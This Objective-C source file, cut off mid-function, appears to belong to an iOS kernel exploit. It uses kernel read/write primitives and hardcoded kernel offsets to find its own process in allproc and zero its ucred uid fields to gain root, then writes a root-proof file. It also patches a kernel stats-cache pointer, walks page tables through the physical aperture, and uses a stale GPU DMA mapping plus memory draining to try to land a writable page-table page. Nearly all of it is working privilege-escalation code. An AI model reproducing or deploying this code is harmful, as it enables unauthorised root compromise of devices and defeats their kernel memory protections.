#import "sptm_bypass.h"
#import "krw.h"

#import <Metal/Metal.h>
#import <sys/mman.h>
#import <sys/resource.h>
#import <sys/stat.h>
#import <errno.h>
#import <string.h>
#import <mach/mach_time.h>
#import <mach/mach.h>
#import <mach/thread_act.h>
#import <mach/thread_info.h>
#import <mach/thread_policy.h>
#import <sched.h>
#import <mach/vm_statistics.h>
#import <unistd.h>
#import <fcntl.h>
#import <sys/sysctl.h>
#import <signal.h>
#import <sys/wait.h>
#import <pthread.h>
#import <pthread/qos.h>

static krw_log_block_t gBypassLogger;
static NSMutableArray<id<MTLBuffer>> *gKeepAliveBuffers;
static uint64_t gSlide;
static BOOL gBulkSessionOpen = NO;

static void BypassLog(NSString *line) {
    if (gBypassLogger) gBypassLogger(line);
}

static uint64_t NowNs(void) {
    static mach_timebase_info_data_t tb;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ mach_timebase_info(&tb); });
    __uint128_t ns = (__uint128_t)mach_absolute_time() * tb.numer / tb.denom;
    return (uint64_t)ns;
}

static uint64_t RegionCanary(uint32_t pageIndex) {
    return 0xCAFEF00D00000000ULL | (uint64_t)(pageIndex & 0xffff);
}

static void FillRegionCanary(uint8_t *base, size_t length, uint32_t regionSeed) {
    const size_t pageSize = (size_t)vm_page_size;
    const size_t pages = length / pageSize;
    for (size_t p = 0; p < pages; ++p) {
        uint64_t *q = (uint64_t *)(base + p * pageSize);
        uint64_t canary = RegionCanary((uint32_t)(p ^ (regionSeed << 16)));
        for (size_t i = 0; i < pageSize / 8; ++i) q[i] = canary;
    }
}

// ---------------------------------------------------------------------------
// KRW helpers: self proc, pmap page-table walk, physical-aperture alias.
// ---------------------------------------------------------------------------

static BOOL KReadBytes(uint64_t address, void *out, size_t size) {
    if (!address || !out || size == 0) return NO;
    return krw_kreadbuf(address, out, size) == KRWStatusOK;
}

static BOOL KReadU64(uint64_t address, uint64_t *value) {
    return KReadBytes(address, value, sizeof(*value));
}

static uint64_t CanonPtr(uint64_t value) {
    if (!value) return 0;
    return (value & 0x7FFFFFFFFFULL) | 0xFFFFFF8000000000ULL;
}

typedef struct {
    BOOL valid;
    uint32_t pid;
    uint64_t proc;
    uint64_t procRO;
    uint64_t task;
    uint64_t map;
    uint64_t pmap;
    uint64_t rootVA;
    uint64_t rootPA;
    uint64_t delta;
    int steps;
} BypassProcInfo;

static BypassProcInfo gProcInfo;

static BOOL ResolveProcInfo(void) {
    memset(&gProcInfo, 0, sizeof(gProcInfo));
    const uint64_t kernprocGlobalStatic = 0xfffffff007e837d0ULL;
    const uint64_t staticBase = 0xfffffff00700c000ULL;
    const uint64_t imageSize = 0x49a0000ULL;
    // allproc.lh_first is in __DATA at a fixed offset on this kernel.
    // New processes are inserted at the head (LIST_INSERT_HEAD), so our
    // freshly-launched process is within a few nodes of the head.  Walking
    // from kernproc instead traverses the entire list (hundreds of proc
    // reads, each costing two ANE carrier loads) and burns the disk reserve.
    const uint64_t allprocGlobalStatic = 0xfffffff00b79c280ULL;
    uint32_t selfPid = (uint32_t)getpid();
    uint64_t found = 0;
    int steps = 0;
    uint64_t imageLo = staticBase + gSlide;
    uint64_t imageHi = imageLo + imageSize;
    uint64_t headRaw = 0;
    if (KReadU64(allprocGlobalStatic + gSlide, &headRaw)) {
        uint64_t cur = CanonPtr(headRaw);
        if (cur && !(cur & 7) && !(cur >= imageLo && cur < imageHi)) {
            for (; steps < 64 && cur; ++steps) {
                uint8_t pbuf[0x68];
                if (!KReadBytes(cur, pbuf, sizeof(pbuf))) break;
                uint64_t pidWord = 0;
                memcpy(&pidWord, pbuf + 0x60, sizeof(pidWord));
                if ((uint32_t)pidWord == selfPid) {
                    found = cur;
                    break;
                }
                uint64_t nextRaw = 0;
                memcpy(&nextRaw, pbuf, sizeof(nextRaw));
                uint64_t next = CanonPtr(nextRaw);
                if (!next || (next & 7) || (next >= imageLo && next < imageHi)) break;
                cur = next;
            }
        }
    }
    if (!found) {
        // Fallback: kernproc is at the allproc tail; le_prev walks toward
        // the newest process.
        uint64_t kernRaw = 0;
        if (!KReadU64(kernprocGlobalStatic + gSlide, &kernRaw)) {
            BypassLog(@"BYPASS KRW kernproc global read failed");
            return NO;
        }
        uint64_t cur = CanonPtr(kernRaw);
        if (!cur) {
            BypassLog(@"BYPASS KRW kernproc pointer zero");
            return NO;
        }
        int tailSteps = 0;
        for (; tailSteps < 4096 && cur; ++tailSteps) {
            uint8_t pbuf[0x68];
            if (!KReadBytes(cur, pbuf, sizeof(pbuf))) break;
            uint64_t pidWord = 0;
            memcpy(&pidWord, pbuf + 0x60, sizeof(pidWord));
            if ((uint32_t)pidWord == selfPid) {
                found = cur;
                steps += tailSteps;
                break;
            }
            uint64_t prevRaw = 0;
            memcpy(&prevRaw, pbuf + 8, sizeof(prevRaw));
            uint64_t prev = CanonPtr(prevRaw);
            if (!prev || (prev & 7) || (prev >= imageLo && prev < imageHi)) break;
            cur = prev;
        }
    }
    if (!found) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS KRW self proc not found pid=%u steps=%d", selfPid, steps]);
        return NO;
    }
    uint64_t roRaw = 0, taskRaw = 0, mapRaw = 0, pmapRaw = 0;
    if (!KReadU64(found + 0x18, &roRaw)) return NO;
    uint64_t ro = CanonPtr(roRaw);
    if (!ro || !KReadU64(ro + 0x8, &taskRaw)) return NO;
    uint64_t task = CanonPtr(taskRaw);
    if (!task || !KReadU64(task + 0x28, &mapRaw)) return NO;
    uint64_t map = CanonPtr(mapRaw);
    if (!map || !KReadU64(map + 0x58, &pmapRaw)) return NO;
    uint64_t pmap = CanonPtr(pmapRaw);
    uint64_t rootVA = 0, rootPA = 0;
    if (!pmap || !KReadU64(pmap, &rootVA) || !KReadU64(pmap + 8, &rootPA)) {
        return NO;
    }
    gProcInfo.pid = selfPid;
    gProcInfo.proc = found;
    gProcInfo.procRO = ro;
    gProcInfo.task = task;
    gProcInfo.map = map;
    gProcInfo.pmap = pmap;
    gProcInfo.rootVA = rootVA;
    gProcInfo.rootPA = rootPA;
    gProcInfo.delta = rootVA - rootPA;
    gProcInfo.steps = steps;
    gProcInfo.valid = rootVA != 0 && rootPA != 0 &&
        (rootVA & 0x3fffULL) == (rootPA & 0x3fffULL);
    BypassLog([NSString stringWithFormat:
        @"BYPASS KRW PROC pid=%u steps=%d proc=0x%llx pmap=0x%llx "
        @"rootVA=0x%llx rootPA=0x%llx delta=0x%llx valid=%d",
        gProcInfo.pid, gProcInfo.steps, gProcInfo.proc, gProcInfo.pmap,
        gProcInfo.rootVA, gProcInfo.rootPA, gProcInfo.delta,
        gProcInfo.valid ? 1 : 0]);
    return gProcInfo.valid;
}

// Direct uid-0 attempt through the existing ANE arbitrary-data write.
// The slow initializeWithError --walk-proc-patch path cannot use the bulk
// session and stalls in ANE unload throttling, so do the same three-qword
// credential patch here while the fast bulk session is open.
static BOOL BypassPatchSelfUcred(void) {
    if (!gProcInfo.valid) {
        BypassLog(@"BYPASS UID_PATCH_REJECT reason=proc_info");
        return NO;
    }
    uint64_t rawUcred = 0, ucred = 0;
    if (!KReadU64(gProcInfo.procRO + 0x30ULL, &rawUcred)) {
        BypassLog(@"BYPASS UID_PATCH_REJECT reason=ucred_ptr_read");
        return NO;
    }
    ucred = CanonPtr(rawUcred);
    if (!ucred || (ucred & 7ULL)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UID_PATCH_REJECT reason=ucred_ptr value=0x%llx raw=0x%llx",
            ucred, rawUcred]);
        return NO;
    }
    uint64_t before[2] = {0, 0};
    if (!KReadBytes(ucred + 0x18ULL, before, sizeof(before))) {
        BypassLog(@"BYPASS UID_PATCH_REJECT reason=ucred_read");
        return NO;
    }
    uint32_t uid0 = (uint32_t)(before[0] & 0xffffffffULL);
    uint32_t uid1 = (uint32_t)(before[0] >> 32);
    uint32_t uid2 = (uint32_t)(before[1] & 0xffffffffULL);
    uint32_t uidHi = (uint32_t)(before[1] >> 32);
    uid_t preUid = getuid();
    uid_t preEuid = geteuid();
    BypassLog([NSString stringWithFormat:
        @"BYPASS UID_PATCH_BEFORE proc=0x%llx ro=0x%llx ucred=0x%llx raw=0x%llx "
        @"fields=%u/%u/%u hi=0x%x q0=0x%llx q1=0x%llx getuid=%u geteuid=%u",
        gProcInfo.proc, gProcInfo.procRO, ucred, rawUcred,
        uid0, uid1, uid2, uidHi, before[0], before[1],
        (unsigned)preUid, (unsigned)preEuid]);

    int z0 = krw_kzero64(ucred + 0x18ULL);
    int z1 = krw_kzero64(ucred + 0x20ULL);
    int m1 = KRWStatusOK;
    if (z1 == KRWStatusOK && uidHi != 0) {
        m1 = krw_kmax64(ucred + 0x20ULL, (uint64_t)uidHi << 32);
    }

    uint64_t after[2] = {0, 0};
    BOOL afterOk = KReadBytes(ucred + 0x18ULL, after, sizeof(after));
    uint32_t a0 = (uint32_t)(after[0] & 0xffffffffULL);
    uint32_t a1 = (uint32_t)(after[0] >> 32);
    uint32_t a2 = (uint32_t)(after[1] & 0xffffffffULL);
    uint32_t aHi = (uint32_t)(after[1] >> 32);
    uid_t postUid = getuid();
    uid_t postEuid = geteuid();
    BypassLog([NSString stringWithFormat:
        @"BYPASS UID_PATCH_AFTER z0=%d z1=%d m1=%d afterOk=%d "
        @"fields=%u/%u/%u hi=0x%x q0=0x%llx q1=0x%llx getuid=%u geteuid=%u",
        z0, z1, m1, afterOk ? 1 : 0, a0, a1, a2, aHi, after[0], after[1],
        (unsigned)postUid, (unsigned)postEuid]);
    return postUid == 0 && postEuid == 0;
}

static void BypassWriteRootProof(void) {
    NSString *docs = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents"];
    NSString *path = [docs stringByAppendingPathComponent:@"r"];
    NSString *text = [NSString stringWithFormat:
        @"uid=%u euid=%u getuid=%u geteuid=%u pid=%d\n",
        (unsigned)getuid(), (unsigned)geteuid(),
        (unsigned)getuid(), (unsigned)geteuid(), (int)getpid()];
    NSError *werr = nil;
    BOOL wrote = [text writeToFile:path atomically:YES
                          encoding:NSUTF8StringEncoding error:&werr];
    chown(path.fileSystemRepresentation, 0, 0);
    chmod(path.fileSystemRepresentation, 0644);
    BypassLog([NSString stringWithFormat:
        @"BYPASS ROOT_PROOF path=%@ wrote=%d error=%@ text=%@",
        path, wrote ? 1 : 0, werr.localizedDescription ?: @"(none)", text]);
}

// host_statistics64 flavor 4 (HOST_VM_INFO64, count 0x68) selects cache slot 1
// at g_host_stats_cache + 0x28.  A dirty slot-1 data pointer (for example left
// by a previously interrupted run or by an unexpected cache fill) makes the
// next LogVMStats call fault in the kernel memcpy.  Keep the live slot record
// observable through the already-open bulk session and repair the pointer
// without a transient zero when the current value is numerically lower than
// the profile's static data buffer.
static const uint64_t kBypassHostStatsSlot1Static =
    0xfffffff00b714128ULL;
static const uint64_t kBypassHostStatsSlot1DataStatic =
    0xfffffff00b802030ULL;

static BOOL ReadHostStatsSlot1(uint64_t words[5]) {
    memset(words, 0, 5 * sizeof(uint64_t));
    return KReadBytes(kBypassHostStatsSlot1Static + gSlide, words,
                      5 * sizeof(uint64_t));
}

static void LogHostStatsSlot1(const char *tag) {
    uint64_t base = kBypassHostStatsSlot1Static + gSlide;
    uint64_t expected = kBypassHostStatsSlot1DataStatic + gSlide;
    uint64_t w[5] = {0};
    BOOL ok = ReadHostStatsSlot1(w);
    BOOL match = ok && w[3] == expected && w[4] == 0x68;
    fprintf(stderr, "%.6f BYPASS HSTATS_DIAG tag=%s ok=%d err=%s\n",
        NSDate.date.timeIntervalSince1970, tag, ok ? 1 : 0,
        ok ? "none" : krw_last_error().UTF8String);
    BypassLog([NSString stringWithFormat:
        @"BYPASS HSTATS tag=%s ok=%d base=0x%llx last=0x%llx cur=0x%llx "
        @"max=0x%llx data=0x%llx expected=0x%llx count=0x%llx match=%d",
        tag, ok ? 1 : 0, base, w[0], w[1], w[2], w[3], expected, w[4],
        match ? 1 : 0]);
}

static BOOL RepairHostStatsSlot1(const char *tag) {
    uint64_t base = kBypassHostStatsSlot1Static + gSlide;
    uint64_t expected = kBypassHostStatsSlot1DataStatic + gSlide;
    uint64_t w[5] = {0};
    if (!ReadHostStatsSlot1(w)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS HSTATS_REPAIR tag=%s read_failed=1", tag]);
        return NO;
    }
    if (w[3] == expected && w[4] == 0x68) return YES;

    BypassLog([NSString stringWithFormat:
        @"BYPASS HSTATS_REPAIR tag=%s bad data=0x%llx expected=0x%llx "
        @"count=0x%llx last=0x%llx cur=0x%llx max=0x%llx",
        tag, w[3], expected, w[4], w[0], w[1], w[2]]);

    int status = KRWStatusPrimitiveFailed;
    if (w[3] < expected) {
        status = krw_kmax64(base + 0x18, expected);
        BypassLog([NSString stringWithFormat:
            @"BYPASS HSTATS_REPAIR tag=%s data_route=kmax status=%d",
            tag, status]);
    } else {
        int zeroStatus = krw_kzero64(base + 0x18);
        if (zeroStatus == KRWStatusOK) {
            status = krw_kmax64(base + 0x18, expected);
        } else {
            status = zeroStatus;
        }
        BypassLog([NSString stringWithFormat:
            @"BYPASS HSTATS_REPAIR tag=%s data_route=zero_max zero_status=%d "
            @"status=%d", tag, zeroStatus, status]);
    }
    if (status != KRWStatusOK) return NO;

    if (w[4] != 0x68) {
        int countStatus = KRWStatusPrimitiveFailed;
        if (w[4] < 0x68) {
            countStatus = krw_kmax64(base + 0x20, 0x68);
        } else {
            int zeroStatus = krw_kzero64(base + 0x20);
            if (zeroStatus == KRWStatusOK) {
                countStatus = krw_kmax64(base + 0x20, 0x68);
            } else {
                countStatus = zeroStatus;
            }
        }
        BypassLog([NSString stringWithFormat:
            @"BYPASS HSTATS_REPAIR tag=%s count_status=%d",
            tag, countStatus]);
        if (countStatus != KRWStatusOK) return NO;
    }

    uint64_t after[5] = {0};
    BOOL ok = ReadHostStatsSlot1(after);
    BOOL match = ok && after[3] == expected && after[4] == 0x68;
    BypassLog([NSString stringWithFormat:
        @"BYPASS HSTATS_REPAIR tag=%s verified=%d data=0x%llx count=0x%llx",
        tag, match ? 1 : 0, after[3], after[4]]);
    return match;
}

typedef struct {
    BOOL ok;
    uint64_t entries[3];
    uint64_t leaf;
    uint64_t pa;
    uint64_t alias;
} BypassPteWalk;

static BOOL BypassPAManaged(uint64_t pa);

static BypassPteWalk WalkUserVA(uint64_t va) {
    BypassPteWalk r;
    memset(&r, 0, sizeof(r));
    if (!gProcInfo.valid) return r;
    const unsigned shifts[3] = { 36, 25, 14 };
    const uint64_t tableMask = 0x0000ffffffffc000ULL;
    uint64_t tableVA = gProcInfo.rootVA;
    for (int level = 0; level < 3; ++level) {
        uint64_t index = (va >> shifts[level]) & 0x7ffULL;
        uint64_t entry = 0;
        if (!KReadU64(tableVA + index * 8, &entry)) return r;
        r.entries[level] = entry;
        if ((entry & 3ULL) != 3ULL) return r;
        if (level < 2) {
            uint64_t childPA = entry & tableMask;
            if (!childPA) return r;
            if (!BypassPAManaged(childPA)) return r;
            tableVA = childPA + gProcInfo.delta;
        } else {
            r.leaf = entry;
            r.pa = entry & tableMask;
            if (!BypassPAManaged(r.pa)) return r;
            r.alias = r.pa + gProcInfo.delta;
            r.ok = YES;
            return r;
        }
    }
    return r;
}

// Walk a contiguous VA range while sharing the L0/L1 entries and reading
// each L2 leaf table in a single bulk read.  This replaces 3 KReadU64 calls
// per page (each a costly ANE model round trip) with a handful of reads for
// an entire 32-page tracked buffer.
static BOOL WalkUserVARange(uint64_t baseVA, size_t count, size_t pageSize,
                            BypassPteWalk *out) {
    if (!gProcInfo.valid || !out || !count || !pageSize) return NO;
    const uint64_t tableMask = 0x0000ffffffffc000ULL;
    uint64_t done = 0;
    uint64_t cachedRegion = ~0ULL;
    uint64_t l0Entry = 0, l1Entry = 0, l2TableVA = 0;
    while (done < count) {
        uint64_t va = baseVA + done * pageSize;
        uint64_t region = va >> 25;
        if (region != cachedRegion) {
            uint64_t l0Index = (va >> 36) & 0x7ffULL;
            if (!KReadU64(gProcInfo.rootVA + l0Index * 8, &l0Entry) ||
                (l0Entry & 3ULL) != 3ULL) return NO;
            uint64_t l1PA = l0Entry & tableMask;
            if (!l1PA || !BypassPAManaged(l1PA)) return NO;
            uint64_t l1Index = (va >> 25) & 0x7ffULL;
            if (!KReadU64(l1PA + gProcInfo.delta + l1Index * 8, &l1Entry) ||
                (l1Entry & 3ULL) != 3ULL) return NO;
            uint64_t l2PA = l1Entry & tableMask;
            if (!l2PA || !BypassPAManaged(l2PA)) return NO;
            l2TableVA = l2PA + gProcInfo.delta;
            cachedRegion = region;
        }
        uint64_t l2Index = (va >> 14) & 0x7ffULL;
        size_t avail = (size_t)(0x800ULL - l2Index);
        if (avail > count - done) avail = count - done;
        uint64_t leaves[2048];
        if (!KReadBytes(l2TableVA + l2Index * 8, leaves, avail * 8))
            return NO;
        for (size_t j = 0; j < avail; ++j) {
            BypassPteWalk r;
            memset(&r, 0, sizeof(r));
            uint64_t leaf = leaves[j];
            r.entries[0] = l0Entry;
            r.entries[1] = l1Entry;
            r.entries[2] = leaf;
            if ((leaf & 3ULL) == 3ULL) {
                uint64_t pa = leaf & tableMask;
                if (pa && BypassPAManaged(pa)) {
                    r.leaf = leaf;
                    r.pa = pa;
                    r.alias = pa + gProcInfo.delta;
                    r.ok = YES;
                }
            }
            out[done + j] = r;
        }
        done += avail;
    }
    return YES;
}

static NSString *PteFlagsString(uint64_t pte) {
    if (pte == 0) return @"empty";
    if ((pte & 3ULL) != 3ULL) {
        return [NSString stringWithFormat:@"invalid(raw=0x%llx)", pte];
    }
    unsigned ap = (unsigned)((pte >> 6) & 3ULL);
    unsigned af = (unsigned)((pte >> 10) & 1ULL);
    unsigned ng = (unsigned)((pte >> 11) & 1ULL);
    unsigned pxn = (unsigned)((pte >> 53) & 1ULL);
    unsigned uxn = (unsigned)((pte >> 54) & 1ULL);
    unsigned wired = (unsigned)((pte >> 58) & 1ULL);
    unsigned sw = (unsigned)((pte >> 59) & 1ULL);
    return [NSString stringWithFormat:
        @"ap=%u af=%u ng=%u pxn=%u uxn=%u wired=%u sw=%u",
        ap, af, ng, pxn, uxn, wired, sw];
}

// ---------------------------------------------------------------------------
// GPU helpers
// ---------------------------------------------------------------------------

static NSString *GPUCopy(id<MTLCommandQueue> queue,
                         id<MTLBuffer> src, NSUInteger srcOffset,
                         id<MTLBuffer> dst, NSUInteger dstOffset,
                         NSUInteger length, uint64_t *elapsedNs) {
    @try {
        id<MTLCommandBuffer> cb = [queue commandBuffer];
        if (!cb) return @"commandBuffer nil";
        id<MTLBlitCommandEncoder> blit = [cb blitCommandEncoder];
        if (!blit) return @"blitCommandEncoder nil";
        [blit copyFromBuffer:src sourceOffset:srcOffset
                    toBuffer:dst destinationOffset:dstOffset
                        size:length];
        [blit endEncoding];
        uint64_t t0 = NowNs();
        [cb commit];
        [cb waitUntilCompleted];
        if (elapsedNs) *elapsedNs = NowNs() - t0;
        if (cb.status != MTLCommandBufferStatusCompleted) {
            return [NSString stringWithFormat:@"status=%ld error=%@",
                (long)cb.status, cb.error.localizedDescription ?: @"(none)"];
        }
        return nil;
    } @catch (NSException *ex) {
        return [NSString stringWithFormat:@"exception=%@", ex.reason];
    }
}

static const uint64_t kArmPteAF = 0x400ULL;

// Test 1: drain the VM free queues with user pages until the tracked
// GPU-mapped physical page is reused; verify the GPU can still write it.
// Test 2: free the page again, land it as a page-table page via sparse fault
// churn, then try to write that live page-table page via the stale GPU mapping.
static void LogVMStats(const char *tag) {
    if (gBulkSessionOpen) {
        if (!RepairHostStatsSlot1(tag)) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS VMSTATS %s skipped hstats_unsafe=1", tag]);
            return;
        }
    }
    vm_statistics64_data_t stats;
    memset(&stats, 0, sizeof(stats));
    mach_msg_type_number_t count = HOST_VM_INFO64_COUNT;
    kern_return_t kr = host_statistics64(mach_host_self(), HOST_VM_INFO64,
                                         (host_info64_t)&stats, &count);
    if (kr != KERN_SUCCESS) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS VMSTATS %s failed kr=%d count=%u", tag, kr, count]);
        return;
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS VMSTATS %s free=%u active=%u inactive=%u wire=%u comp=%u internal=%u external=%u",
        tag, stats.free_count, stats.active_count, stats.inactive_count,
        stats.wire_count, stats.compressor_page_count,
        stats.internal_page_count, stats.external_page_count]);
}

typedef struct {
    const char *name;
    uint8_t *base;
    uint32_t seed;
    uint64_t canary;
    BOOL havePT;
    uint64_t pa;
    uint64_t alias;
    BOOL found;
    int kind;        // 1 = user data page, 2 = page-table-like
    int chunk;
    size_t page;
    uint8_t *va;
    uint64_t lastWord;
} TrackPage;

static void RunStaleReuseExperiment(id<MTLDevice> device,
                                    id<MTLCommandQueue> queue) {
    const size_t pageSize = (size_t)vm_page_size;
    const size_t trackPages = 16;
    const size_t trackLen = trackPages * pageSize;
    BypassLog(@"BYPASS STALE_REUSE BEGIN");

    TrackPage ctrl;
    memset(&ctrl, 0, sizeof(ctrl));
    ctrl.name = "ctrl";
    ctrl.seed = 9;
    ctrl.canary = RegionCanary((uint32_t)(0 ^ (ctrl.seed << 16)));

    TrackPage gpu;
    memset(&gpu, 0, sizeof(gpu));
    gpu.name = "gpu";
    gpu.seed = 8;
    gpu.canary = RegionCanary((uint32_t)(0 ^ (gpu.seed << 16)));

    ctrl.base = mmap(NULL, trackLen, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANON, -1, 0);
    gpu.base = mmap(NULL, trackLen, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANON, -1, 0);
    if (ctrl.base == MAP_FAILED || gpu.base == MAP_FAILED) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS STALE_REUSE mmap failed errno=%d", errno]);
        return;
    }
    FillRegionCanary(ctrl.base, trackLen, ctrl.seed);
    FillRegionCanary(gpu.base, trackLen, gpu.seed);

    id<MTLBuffer> gpuBuf = [device newBufferWithBytesNoCopy:gpu.base
                                                     length:trackLen
                                                    options:MTLResourceStorageModeShared
                                                deallocator:nil];
    if (!gpuBuf) {
        BypassLog(@"BYPASS STALE_REUSE noCopy failed");
        return;
    }
    [gKeepAliveBuffers addObject:gpuBuf];
    id<MTLBuffer> readback = [device newBufferWithLength:trackLen
                                                 options:MTLResourceStorageModeShared];
    id<MTLBuffer> writer = [device newBufferWithLength:pageSize
                                               options:MTLResourceStorageModeShared];
    if (!readback || !writer) {
        BypassLog(@"BYPASS STALE_REUSE aux buffer alloc failed");
        return;
    }

    NSString *err = GPUCopy(queue, gpuBuf, 0, readback, 0, trackLen, NULL);
    BypassLog([NSString stringWithFormat:
        @"BYPASS STALE_REUSE GPU_READ err=%@ first=%016llx expect=%016llx",
        err ?: @"none",
        err ? 0 : ((const uint64_t *)readback.contents)[0], gpu.canary]);

    uint64_t *wq = (uint64_t *)writer.contents;
    for (size_t i = 0; i < pageSize / 8; ++i) {
        wq[i] = 0xFEEDFACE11110000ULL;
    }
    err = GPUCopy(queue, writer, 0, gpuBuf, 0, pageSize, NULL);
    BypassLog([NSString stringWithFormat:
        @"BYPASS STALE_REUSE GPU_WRITE_BEFORE err=%@ cpuFirst=%016llx expect=%016llx",
        err ?: @"none", ((uint64_t *)gpu.base)[0], 0xFEEDFACE11110000ULL]);

    BypassPteWalk cw = WalkUserVA((uint64_t)ctrl.base);
    if (cw.ok) {
        ctrl.havePT = YES;
        ctrl.pa = cw.pa;
        ctrl.alias = cw.alias;
        BypassLog([NSString stringWithFormat:
            @"BYPASS STALE_REUSE PT_CTRL va=0x%llx leaf=0x%llx [%s] pa=0x%llx alias=0x%llx",
            (uint64_t)ctrl.base, cw.leaf, PteFlagsString(cw.leaf).UTF8String,
            ctrl.pa, ctrl.alias]);
    }
    BypassPteWalk gw = WalkUserVA((uint64_t)gpu.base);
    if (!gw.ok) {
        BypassLog(@"BYPASS STALE_REUSE PT_GPU walk failed");
        return;
    }
    gpu.havePT = YES;
    gpu.pa = gw.pa;
    gpu.alias = gw.alias;
    BypassLog([NSString stringWithFormat:
        @"BYPASS STALE_REUSE PT_GPU va=0x%llx leaf=0x%llx [%s] pa=0x%llx alias=0x%llx",
        (uint64_t)gpu.base, gw.leaf, PteFlagsString(gw.leaf).UTF8String,
        gpu.pa, gpu.alias]);

    FillRegionCanary(gpu.base, trackLen, gpu.seed);
    munmap(ctrl.base, trackLen);
    munmap(gpu.base, trackLen);
    BypassPteWalk cwPost = WalkUserVA((uint64_t)ctrl.base);
    BypassPteWalk gwPost = WalkUserVA((uint64_t)gpu.base);
    BypassLog([NSString stringWithFormat:
        @"BYPASS STALE_REUSE RELEASED ctrlPTE=0x%llx gpuPTE=0x%llx",
        cwPost.entries[2], gwPost.entries[2]]);
    LogVMStats("BEFORE_DRAIN");

    // ---- Phase 1: drain the VM free queues with 64 MB user chunks. ----
    const size_t chunkSize = (size_t)64ULL << 20;
    const int maxChunks = 72; // up to 4.5 GB
    uint8_t *chunks[72] = {0};
    int chunkCount = 0;
    TrackPage *tracks[2] = { &ctrl, &gpu };

    for (int c = 0; c < maxChunks; ++c) {
        uint8_t *chunk = mmap(NULL, chunkSize, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
        if (chunk == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS DRAIN mmap stopped chunk=%d mb=%d errno=%d",
                c, c * 64, errno]);
            break;
        }
        chunks[chunkCount++] = chunk;
        const size_t pages = chunkSize / pageSize;
        for (size_t p = 0; p < pages; ++p) {
            uint64_t *pq = (uint64_t *)(chunk + p * pageSize);
            pq[0] = 0xD000000000000000ULL | ((uint64_t)c << 32) |
                (uint64_t)p;
        }

        for (int t = 0; t < 2; ++t) {
            TrackPage *tr = tracks[t];
            if (!tr->havePT || tr->found) continue;
            uint64_t w = 0;
            KReadU64(tr->alias, &w);
            tr->lastWord = w;
            if (w != tr->canary) {
                tr->found = YES;
                if ((w & 0xffff000000000000ULL) == 0xD000000000000000ULL) {
                    tr->kind = 1;
                    tr->chunk = (int)((w >> 32) & 0xffff);
                    tr->page = (size_t)(w & 0xffffffffULL);
                    if (tr->chunk >= 0 && tr->chunk < chunkCount &&
                        tr->page < pages) {
                        tr->va = chunks[tr->chunk] + tr->page * pageSize;
                    }
                } else if ((w & 3ULL) == 3ULL) {
                    tr->kind = 2;
                } else {
                    tr->kind = 3;
                }
                BypassLog([NSString stringWithFormat:
                    @"BYPASS DRAIN_REUSED name=%s chunk=%d mb=%d kind=%d chunkIdx=%d page=%zu va=%p w=%016llx",
                    tr->name, c, (c + 1) * 64, tr->kind, tr->chunk, tr->page,
                    tr->va, w]);
            }
        }

        if ((c % 4) == 3 || gpu.found || ctrl.found) {
            vm_statistics64_data_t st;
            memset(&st, 0, sizeof(st));
            mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
            uint32_t freeCount = 0;
            if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                                  (host_info64_t)&st, &cnt) == KERN_SUCCESS) {
                freeCount = st.free_count;
            }
            BypassLog([NSString stringWithFormat:
                @"BYPASS DRAIN chunk=%d mb=%d free=%u ctrl=%016llx gpu=%016llx",
                c, (c + 1) * 64, freeCount, ctrl.lastWord, gpu.lastWord]);
        }
        if (gpu.found) break;
    }

    LogVMStats("AFTER_DRAIN");
    BypassLog([NSString stringWithFormat:
        @"BYPASS DRAIN RESULT ctrl_found=%d ctrl_kind=%d ctrl_chunk=%d "
        @"gpu_found=%d gpu_kind=%d gpu_chunk=%d gpu_page=%zu gpu_va=%p chunks=%d",
        ctrl.found ? 1 : 0, ctrl.kind, ctrl.chunk,
        gpu.found ? 1 : 0, gpu.kind, gpu.chunk, gpu.page, gpu.va, chunkCount]);

    if (gpu.found && gpu.kind == 1 && gpu.va) {
        uint64_t *rq = (uint64_t *)gpu.va;
        for (size_t i = 0; i < pageSize / 8; ++i) {
            rq[i] = 0xCAFEBABE22220000ULL | (uint32_t)gpu.page;
        }
        err = GPUCopy(queue, writer, 0, gpuBuf, 0, pageSize, NULL);
        BypassLog([NSString stringWithFormat:
            @"BYPASS STALE_DMA_WRITE gpuErr=%@ newVAFirst=%016llx expect=%016llx landed=%d",
            err ?: @"none", rq[0], 0xFEEDFACE11110000ULL,
            rq[0] == 0xFEEDFACE11110000ULL ? 1 : 0]);

        if (munmap(gpu.va, pageSize) != 0) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS REFREE munmap failed errno=%d", errno]);
            return;
        }
        BypassLog([NSString stringWithFormat:
            @"BYPASS REFREE done va=%p", gpu.va]);

        // ---- Phase 2: sparse fault churn; try to land tracked PA as a leaf
        //      page table (allocation order: data page then leaf table). ----
        const size_t sparseChunk = (size_t)1ULL << 30;
        const size_t sparseStep = (size_t)32ULL << 20;
        int landedPT = 0;
        uint64_t ptIndex = 0, ptOrig = 0;
        int attempts = 0;
        for (int sc = 0; sc < 7 && !landedPT; ++sc) {
            uint8_t *sr = mmap(NULL, sparseChunk, PROT_NONE,
                               MAP_PRIVATE | MAP_ANON | MAP_NORESERVE, -1, 0);
            if (sr == MAP_FAILED) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS PTCHURN reserve stopped sc=%d errno=%d", sc, errno]);
                break;
            }
            for (size_t off = 0; off < sparseChunk && !landedPT;
                 off += sparseStep) {
                uint8_t *va = sr + off;
                if (mprotect(va, pageSize, PROT_READ | PROT_WRITE) != 0) {
                    continue;
                }
                *va = 0xAB;
                ++attempts;
                const uint64_t idx = ((uint64_t)va >> 14) & 0x7ffULL;
                uint64_t w0 = 0, widx = 0;
                KReadU64(gpu.alias, &w0);
                KReadU64(gpu.alias + idx * 8, &widx);
